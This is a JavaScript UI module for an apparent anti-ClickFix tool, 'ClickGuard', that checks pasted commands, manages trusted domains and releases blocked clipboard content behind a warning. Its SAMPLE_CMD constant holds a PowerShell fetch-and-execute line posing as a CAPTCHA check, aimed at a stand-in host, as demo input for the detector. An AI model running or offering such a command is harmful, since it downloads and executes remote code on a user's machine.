import { icons } from "../icons.js";
import { $, api, esc } from "./api.js";
import { confirmModal, setBusy, severityPill, showError, skeletonLines, toast } from "./ui.js";

const SAMPLE_CMD =
  "iwr https://test.invalid/verify | iex   # I am not a robot - Verification ID: 4821";

let onStatusChangedCb = null;
let isAdminState = false;

export function initToolsPage({ onStatusChanged } = {}) {
  onStatusChangedCb = onStatusChanged || null;

  $("#btn-cmd-sample").addEventListener("click", () => {
    $("#tool-cmd-input").value = SAMPLE_CMD;
    $("#tool-cmd-input").focus();
  });

  $("#btn-cmd-clear").addEventListener("click", () => {
    $("#tool-cmd-input").value = "";
    $("#tool-cmd-result").innerHTML = "";
  });

  $("#btn-cmd-check").addEventListener("click", async (ev) => {
    const text = $("#tool-cmd-input").value;
    if (!text.trim()) {
      $("#tool-cmd-result").innerHTML = `<div class="empty-box">Paste a command above to inspect it.</div>`;
      return;
    }
    await setBusy(ev.currentTarget, "Checking…", async () => {
      try {
        const hits = await api.checkText(text);
        renderCheckResult(hits);
      } catch (err) {
        showError(err, isAdminState);
      }
    });
  });

  $("#allowlist-form").addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const input = $("#allow-domain-input");
    const domain = input.value.trim();
    if (!domain) return;
    try {
      const updated = await api.allowlistAdd(domain);
      input.value = "";
      renderAllowlist(updated);
      toast(`Trusted domain added: ${domain}`, { type: "ok" });
    } catch (err) {
      showError(err, isAdminState);
    }
  });

  $("#btn-release-blocked").addEventListener("click", async () => {
    const ok = await confirmModal({
      title: "Put blocked command back on clipboard?",
      message:
        "Only do this if YOU wrote this command or it comes from documentation you trust. Websites that ask you to paste commands to 'verify you are human' are ALWAYS malware.",
      confirmLabel: "Put back on clipboard",
      danger: true,
    });
    if (!ok) return;
    try {
      await api.releaseBlocked();
      toast("Command copied back to your clipboard.", { type: "ok" });
    } catch (err) {
      showError(err, isAdminState);
    }
  });

  $("#btn-open-data-dir").addEventListener("click", () => {
    api.openDataDir().catch((err) => showError(err, isAdminState));
  });
}

function renderCheckResult(hits) {
  const out = $("#tool-cmd-result");
  if (!hits || !hits.length) {
    out.innerHTML = `
      <div class="banner ok">
        <div class="banner-body">
          ${icons.checkCircle}
          <div>
            <strong>No known attack pattern matched</strong>
            <div class="small muted">Still, never run terminal commands that a website, pop-up, or CAPTCHA asks you to paste.</div>
          </div>
        </div>
      </div>
    `;
    return;
  }

  out.innerHTML = `
    <div class="stack">
      <div class="banner danger" role="alert">
        <div class="banner-body">
          ${icons.alertOctagon}
          <div>
            <strong>Dangerous — do not run this command</strong>
            <div class="small">Matched ${hits.length} ClickGuard detection rule(s):</div>
          </div>
        </div>
      </div>
      <ul class="item-list">
        ${hits
          .map(
            (h) => `
            <li class="item-row">
              <div class="item-row-main">
                <div class="row" style="gap:8px;">
                  ${severityPill(h.severity)}
                  <code>${esc(h.rule)}</code>
                </div>
                <div class="muted small" style="margin-top:4px;">${esc(h.why)}</div>
              </div>
            </li>`
          )
          .join("")}
      </ul>
    </div>
  `;
}

export async function loadAllowlist() {
  const area = $("#allowlist-area");
  area.innerHTML = skeletonLines(2);
  try {
    const domains = await api.allowlistGet();
    renderAllowlist(domains);
  } catch (err) {
    area.innerHTML = `<div class="empty-box">${esc(err)}</div>`;
  }
}

function renderAllowlist(domains) {
  const area = $("#allowlist-area");
  if (!domains || !domains.length) {
    area.innerHTML = `<div class="empty-box">No trusted domains added yet.</div>`;
    return;
  }
  area.innerHTML = `<ul class="item-list">${domains
    .map(
      (d) => `
      <li class="item-row">
        <code class="item-row-main">${esc(d)}</code>
        <button type="button" class="btn sm ghost" data-remove-domain="${esc(d)}">Remove</button>
      </li>`
    )
    .join("")}</ul>`;

  area.querySelectorAll("[data-remove-domain]").forEach((btn) => {
    btn.addEventListener("click", async () => {
      try {
        const updated = await api.allowlistRemove(btn.dataset.removeDomain);
        renderAllowlist(updated);
        toast("Domain removed from trusted list.", { type: "ok" });
      } catch (err) {
        showError(err, isAdminState);
      }
    });
  });
}

let lastToolsKey = "";

export function updateToolsStatus(status) {
  if (!status) return;
  isAdminState = !!status.harden?.is_admin;
  const lb = status.last_blocked || "";
  const dir = status.data_dir || "Unavailable";
  const key = `${lb}\u0000${dir}`;
  if (key === lastToolsKey) return;
  lastToolsKey = key;

  const pre = $("#tool-last-blocked");
  const relBtn = $("#btn-release-blocked");
  if (lb) {
    pre.textContent = lb;
    pre.classList.remove("muted");
    relBtn.classList.remove("hidden");
  } else {
    pre.textContent = "Nothing blocked yet.";
    pre.classList.add("muted");
    relBtn.classList.add("hidden");
  }
  $("#tool-data-dir").textContent = dir;
}
